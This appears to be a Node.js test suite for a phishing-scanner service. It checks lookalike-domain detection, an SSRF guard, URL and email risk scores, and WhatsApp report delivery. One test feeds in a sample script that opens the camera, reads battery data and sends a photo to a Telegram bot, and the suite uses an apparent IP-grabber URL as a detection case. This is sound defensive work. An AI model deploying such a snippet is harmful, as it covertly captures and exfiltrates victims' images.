import test from 'node:test';
import assert from 'node:assert/strict';
import http from 'node:http';
import { createRequire } from 'node:module';
import { detectBrandImpersonation, extractUrlsFromText, scoreToVerdict } from '../lib/heuristics.js';
import { isPrivateIp, inspectHtmlSignals } from '../lib/httpClient.js';
import { analyzeUrl, normalizeUrlInput } from '../lib/urlAnalyzer.js';
import { analyzeEmail, parseEmailInput } from '../lib/emailAnalyzer.js';
import { createServer } from '../server.js';

test('heuristics: detects brand lookalike and allows exact official domain', () => {
  assert.equal(detectBrandImpersonation('github.com'), null);
  const hit = detectBrandImpersonation('micros0ft-login.xyz');
  assert.ok(hit);
  assert.equal(hit.brand, 'microsoft.com');
});

test('heuristics: extracts unique URLs from email body', () => {
  const urls = extractUrlsFromText('Click https://example.com/a, or visit https://test.org/b.');
  assert.deepEqual(urls, ['https://example.com/a', 'https://test.org/b']);
});

test('heuristics: scoreToVerdict maps thresholds properly', () => {
  assert.equal(scoreToVerdict(10).level, 'safe');
  assert.equal(scoreToVerdict(45).level, 'warning');
  assert.equal(scoreToVerdict(80).level, 'danger');
});

test('SSRF guard: identifies private and loopback IPs', () => {
  assert.equal(isPrivateIp('127.0.0.1'), true);
  assert.equal(isPrivateIp('10.0.0.5'), true);
  assert.equal(isPrivateIp('192.168.1.10'), true);
  assert.equal(isPrivateIp('8.8.8.8'), false);
});

test('urlAnalyzer: flags high-risk phishing URL heuristically', async () => {
  const report = await analyzeUrl('http://paypa1-verify.xyz/login/update', { skipNetwork: true });
  assert.equal(report.type, 'url');
  assert.ok(report.score >= 60);
  assert.equal(report.level, 'danger');
});

test('urlAnalyzer: flags Telegram bot / free-host IP-grabber links as High Risk', async () => {
  const report = await analyzeUrl('https://famofcfallxd.serv00.net/c/?id=5700619332', { skipNetwork: true });
  assert.equal(report.level, 'danger');
  assert.ok(report.score >= 60, `Expected score >= 60, got ${report.score}`);
});

test('httpClient: inspectHtmlSignals detects camera, battery, and Telegram bot exfiltration', () => {
  const html = '<script>navigator.mediaDevices.getUserMedia({video:true}); navigator.getBattery(); fetch("https://api.telegram.org/bot123/sendPhoto");</script>';
  const signals = inspectHtmlSignals(html);
  const ids = signals.map((s) => s.id);
  assert.ok(ids.includes('camera'));
  assert.ok(ids.includes('battery'));
  assert.ok(ids.includes('telegram'));
});

test('urlAnalyzer: scores clean educational URL as low risk', async () => {
  const report = await analyzeUrl('https://stanford.edu', { skipNetwork: true });
  assert.equal(report.level, 'safe');
  assert.ok(report.score < 30);
});

test('urlAnalyzer: rejects invalid URLs', () => {
  assert.throws(() => normalizeUrlInput('not a valid domain'), /Invalid URL format|valid domain/i);
  assert.throws(() => normalizeUrlInput('localhost-only'), /valid domain/i);
});

test('emailAnalyzer: flags disposable email + phishing body lures', async () => {
  const report = await analyzeEmail(
    'awards@mailinator.com',
    'URGENT: Verify your account within 24 hours and pay processing fee at http://fake-award.xyz/claim',
    { skipNetwork: true }
  );
  assert.equal(report.type, 'email');
  assert.equal(report.level, 'danger');
  assert.ok(report.score >= 60);
  assert.equal(report.intelligence.embeddedUrls.length, 1);
});

test('emailAnalyzer: rejects invalid email syntax', () => {
  assert.throws(() => parseEmailInput('bad-email'), /Invalid email/i);
});

test('server: serves health, index.html, and validates bad API payloads', async () => {
  const server = createServer();
  await new Promise((resolve) => server.listen(0, '127.0.0.1', resolve));
  const { port } = server.address();
  const baseUrl = `http://127.0.0.1:${port}`;

  try {
    const healthRes = await fetch(`${baseUrl}/api/health`);
    assert.equal(healthRes.status, 200);
    const healthJson = await healthRes.json();
    assert.equal(healthJson.status, 'ok');

    const homeRes = await fetch(`${baseUrl}/`);
    assert.equal(homeRes.status, 200);
    const html = await homeRes.text();
    assert.ok(html.includes('CyberReport'));

    const badUrlRes = await fetch(`${baseUrl}/api/analyze/url`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ url: '' }),
    });
    assert.equal(badUrlRes.status, 400);

    const badEmailRes = await fetch(`${baseUrl}/api/analyze/email`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ email: 'invalid' }),
    });
    assert.equal(badEmailRes.status, 400);

    const badWaRes = await fetch(`${baseUrl}/api/whatsapp/send`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ name: '', whatsappNumber: '123' }),
    });
    assert.equal(badWaRes.status, 400);

    // Mode B queue test (when RAGANORK_API_URL is unset)
    const prevKey = process.env.CYBERSCAN_API_KEY;
    const prevUrl = process.env.RAGANORK_API_URL;
    process.env.CYBERSCAN_API_KEY = 'queue-secret-123';
    delete process.env.RAGANORK_API_URL;

    try {
      const qPayload = {
        name: 'Syam',
        whatsappNumber: '919876543210',
        report: {
          type: 'url',
          target: { normalizedUrl: 'https://example.com' },
          verdict: 'Low Risk / Likely Safe',
          level: 'safe',
          score: 5,
          findings: [],
          scannedAt: '2026-12-11T11:00:00.000Z',
        },
      };
      const queueRes = await fetch(`${baseUrl}/api/whatsapp/send`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify(qPayload),
      });
      assert.equal(queueRes.status, 200);
      const queueJson = await queueRes.json();
      assert.equal(queueJson.success, true);
      assert.equal(queueJson.queued, true);

      const unauthPending = await fetch(`${baseUrl}/api/whatsapp/pending`);
      assert.equal(unauthPending.status, 401);

      const pendingRes = await fetch(`${baseUrl}/api/whatsapp/pending`, {
        headers: { 'x-api-key': 'queue-secret-123' },
      });
      assert.equal(pendingRes.status, 200);
      const pendingJson = await pendingRes.json();
      assert.equal(pendingJson.jobs.length, 1);
      assert.equal(pendingJson.jobs[0].whatsappNumber, '919876543210');

      const emptyRes = await fetch(`${baseUrl}/api/whatsapp/pending`, {
        headers: { 'x-api-key': 'queue-secret-123' },
      });
      const emptyJson = await emptyRes.json();
      assert.equal(emptyJson.jobs.length, 0);
    } finally {
      if (prevKey === undefined) delete process.env.CYBERSCAN_API_KEY;
      else process.env.CYBERSCAN_API_KEY = prevKey;
      if (prevUrl === undefined) delete process.env.RAGANORK_API_URL;
      else process.env.RAGANORK_API_URL = prevUrl;
    }
  } finally {
    server.close();
  }
});

test('raganork cyberscan-api: authenticates, formats, sends via BotManager, and prevents duplicates', async () => {
  const require = createRequire(import.meta.url);
  const { handleCyberScanRequest } = require('../raganork-integration/core/cyberscan-api.js');

  const prevEnabled = process.env.CYBERSCAN_ENABLED;
  const prevKey = process.env.CYBERSCAN_API_KEY;
  process.env.CYBERSCAN_ENABLED = 'true';
  process.env.CYBERSCAN_API_KEY = 'test-secret-123';

  const sentMessages = [];
  const mockManager = {
    connectedBots: () => [
      {
        sessionId: 'session1',
        isConnected: true,
        sock: {
          onWhatsApp: async () => [{ exists: true }],
        },
        sendMessage: async (jid, message) => {
          sentMessages.push({ jid, message });
          return { key: { id: 'msg-1', remoteJid: jid } };
        },
      },
    ],
  };

  const server = http.createServer(async (req, res) => {
    if (await handleCyberScanRequest(req, res, mockManager)) return;
    res.writeHead(404);
    res.end();
  });

  await new Promise((resolve) => server.listen(0, '127.0.0.1', resolve));
  const { port } = server.address();
  const url = `http://127.0.0.1:${port}/api/cyberscan/report`;

  try {
    // 1. Unauthorized without API key
    const unauth = await fetch(url, { method: 'POST', body: '{}' });
    assert.equal(unauth.status, 401);

    // 2. Authorized valid report
    const payload = {
      name: 'Syam',
      whatsappNumber: '+91 98765 43210',
      target: 'https://example.com',
      type: 'url',
      status: 'High Risk',
      riskLevel: 'danger',
      score: 85,
      details: ['Phishing keyword match'],
      technicalDetails: ['Domain Age: 2 days'],
      scannedAt: '2026-12-11T10:30:00.000Z',
    };
    const okRes = await fetch(url, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json', 'x-api-key': 'test-secret-123' },
      body: JSON.stringify(payload),
    });
    assert.equal(okRes.status, 200);
    const okJson = await okRes.json();
    assert.equal(okJson.success, true);
    assert.equal(okJson.recipient, '919876543210');
    assert.equal(sentMessages.length, 1);
    assert.equal(sentMessages[0].jid, '919876543210@s.whatsapp.net');
    assert.ok(sentMessages[0].message.text.includes('CYBERSCAN SECURITY REPORT'));
    assert.ok(sentMessages[0].message.text.includes('Syam'));

    // 3. Duplicate request blocked
    const dupRes = await fetch(url, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json', 'x-api-key': 'test-secret-123' },
      body: JSON.stringify(payload),
    });
    assert.equal(dupRes.status, 409);
  } finally {
    server.close();
    if (prevEnabled === undefined) delete process.env.CYBERSCAN_ENABLED;
    else process.env.CYBERSCAN_ENABLED = prevEnabled;
    if (prevKey === undefined) delete process.env.CYBERSCAN_API_KEY;
    else process.env.CYBERSCAN_API_KEY = prevKey;
  }
});
